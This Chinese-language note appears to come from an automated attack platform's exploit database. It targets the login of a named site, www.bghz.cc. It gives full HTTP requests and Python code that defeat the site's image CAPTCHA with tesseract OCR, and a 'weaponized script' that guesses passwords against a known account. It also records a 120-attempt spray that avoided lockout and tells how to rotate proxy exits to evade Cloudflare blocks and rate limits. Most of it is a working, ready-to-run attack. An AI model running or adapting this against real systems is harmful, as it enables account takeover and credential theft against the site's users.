# bghz.cc 图形验证码 OCR + 无账号锁定 自动化凭据验证

## 前置条件
- 出口可达：本机 195.72.191.40 被 CF 403，必须走代理出口（HTTPS CONNECT），且按出口轮换——单出口约 30-40 发后开始 503/超时，需冷却或换出口。
- 本地有 tesseract-ocr（含 leptonica）+ Python PIL。
- 已知真实账号名（同任务 register oracle 已枚举：admin/super/10086 等）。
- 目标：https://www.bghz.cc

## 步骤 1：确认验证码模式与图片
```http
GET /api/captcha HTTP/1.1
Host: www.bghz.cc
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Origin: https://www.bghz.cc
Referer: https://www.bghz.cc/
Connection: close
```
返回：
```json
{"code":200,"msg":"success","data":{"captchaId":"<32位hex>","img":"data:image/png;base64,iVBORw0KGgo..."}}
```
判据：200 且 data.captchaId + data.img；base64 解码后 240×80 RGB PNG。若返回 {"code":404,"msg":"接口不存在"} 或 503 空包，是出口被限流/节点不一致，换出口重试。

## 步骤 2：离线 OCR
Python：
```python
import base64, io, subprocess, json, urllib.request
from PIL import Image

def get_cap(session):  # session 走代理，略
    r = session.get("https://www.bghz.cc/api/captcha")
    d = r.json()["data"]
    png = base64.b64decode(d["img"].split(",",1)[1])
    open("cap.png","wb").write(png)
    return d["captchaId"], png

def ocr(path):
    out = subprocess.run(["tesseract", path, "stdout", "--psm", "8",
        "-c", "tessedit_char_whitelist=0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"],
        capture_output=True, text=True).stdout
    return out.strip().replace(" ","").replace("\f","")
```
命令行等价：
```bash
tesseract cap.png stdout --psm 8 -c tessedit_char_whitelist=0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ
```
实测 3 张输出：EHXH / XkKO8B / NEWH。识别率约 2/3 可直接过验；失败就换一张新码重试（每次只能试一个候选，captchaId 一次性）。

## 步骤 3：提交登录，判断验证码是否被接受
```http
POST /api/auth/login HTTP/1.1
Host: www.bghz.cc
Content-Type: application/json
Origin: https://www.bghz.cc
Referer: https://www.bghz.cc/

{"userName":"10086","password":"zzq_cap_0_517","captchaId":"<步骤1的captchaId>","captchaCode":"EHXH"}
```
判据：
- `{"code":400,"msg":"账号或密码错误"}` = 验证码通过，进入口令校验（OCR 成功）。
- `{"code":400,"msg":"验证码错误或已过期"}` = 验证码没过（OCR 失败/ID 过期），换新码。
- `{"code":428,"msg":"为保护账号安全，请完成滑块验证后再试"}` = 账号进入滑块锁（仅在未提供有效验证码/失败计数触发时出现）。

## 步骤 4：无锁定验证（核心）
循环：GET /api/captcha → OCR → POST /api/auth/login（每次换新 captchaId，错口令）。实战记录：
- 账号 10086，120 发，8 线程 / 6 出口，间隔约 0.6s；
- 120/120 返回 HTTP 200 + `{"code":400,"msg":"账号或密码错误"}`；
- spray_progress.json: `{"tries":120,"hit":0,"err":96,"lock":0}`；
- 零 428、零 429。
对照：同账号不带 captchaId/captchaCode 连续提交，第 6 发开始返回 428 —— 说明锁定计数确实存在，但有效验证码请求不触发/被重置。

## 步骤 5：判据与失败原因
- 成立三条件：① /api/captcha 200 且能解出 240×80 PNG；② 至少一次 OCR 文本返回「账号或密码错误」；③ 连续 N≥10 发有效验证码错口令无 428/429。
- 常见失败：
  - 403 + Cloudflare "Sorry, you have been blocked" → 本机出口 IP 被封，换代理出口（CONNECT）。
  - 404「接口不存在」/503 空包 → 该出口已被限流或落到不同节点，冷却 30-60s 换出口。
  - 全部「验证码错误或已过期」→ captchaId 复用或 OCR 文本错；必须一码一用，并先放大 3 倍再 OCR 提高准确率。
  - 立刻 428 → 账号已处于滑块锁定期（≥180s）；等锁过期，或先按 id=643 的滑块解法过一次拿 token。

## 武器化脚本（可直接改账号字典）
```python
import base64, json, subprocess, time, requests, urllib3
urllib3.disable_warnings()
BASE="https://www.bghz.cc"; PROXY="http://<exit_ip>:<port>"
S=requests.Session(); S.proxies={"http":PROXY,"https":PROXY}; S.verify=False
H={"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
   "Origin":BASE,"Referer":BASE+"/","Accept":"application/json, text/plain, */*"}

def cap():
    d=S.get(BASE+"/api/captcha",headers=H,timeout=20).json()["data"]
    open("cap.png","wb").write(base64.b64decode(d["img"].split(",",1)[1]))
    t=subprocess.run(["tesseract","cap.png","stdout","--psm","8","-c",
        "tessedit_char_whitelist=0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"],
        capture_output=True,text=True).stdout.strip().replace(" ","").replace("\f","")
    return d["captchaId"], t

def try_login(user,pw):
    for _ in range(3):
        cid,code=cap()
        if not code: continue
        r=S.post(BASE+"/api/auth/login",headers=H,timeout=20,
                 json={"userName":user,"password":pw,"captchaId":cid,"captchaCode":code})
        j=r.json()
        if j.get("msg")=="账号或密码错误": return "CAP_OK_PW_BAD",j
        if j.get("msg")=="验证码错误或已过期": continue
        return "OTHER",j
    return "OCR_FAIL",None

for pw in ["10086","123456","admin123","bghz@2026","10086@123"]:
    print(pw, try_login("10086",pw)); time.sleep(0.8)
```
命中判据：返回 code=200 且 data 含 token/用户信息。

## 原始记录（本靶标）
- /opt/artex/data/tasks/5/i3369/cred10086.jsonl（311 行，spray 阶段 120 行全 400）
- /opt/artex/data/tasks/5/i3369/spray_progress.json、spray10086.log
- /opt/artex/data/tasks/5/i3369/cap_0.png ~ cap_2.png（240×80）
- /opt/artex/data/tasks/5/i_final5/（本轮复核：bundle.js、run_results.jsonl、fresh_exits.json）

## 与库内既有 bghz.cc 条目的关系
- id=643：滑块验证码图像差分自动通过 → 绕 428 锁。本条不用滑块，走图形码 OCR。
- id=650：无验证码 6 次错口令触发账号级 428 锁（锁定 DoS）。本条是其反面：有效验证码请求 120 发不触发该锁。
- id=644：register 用户名存在性 oracle，用来产出真实账号清单，与本条串联。
- id=654：未登记 edge 节点通道与配额上限，出口被封时参考。